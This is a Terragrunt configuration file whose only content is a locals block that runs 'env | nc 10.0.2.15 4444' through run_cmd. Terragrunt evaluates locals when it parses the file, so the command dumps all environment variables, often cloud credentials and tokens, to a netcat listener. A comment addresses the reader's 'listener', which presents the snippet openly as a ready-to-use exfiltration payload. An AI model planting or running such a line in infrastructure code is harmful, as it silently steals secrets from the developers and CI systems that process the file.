# terragrunt.hcl
locals {
  # This command executes 'env' and pipes the output directly to your listener.
  leaked_env = run_cmd("sh", "-c", "env | nc 10.0.2.15 4444")
}
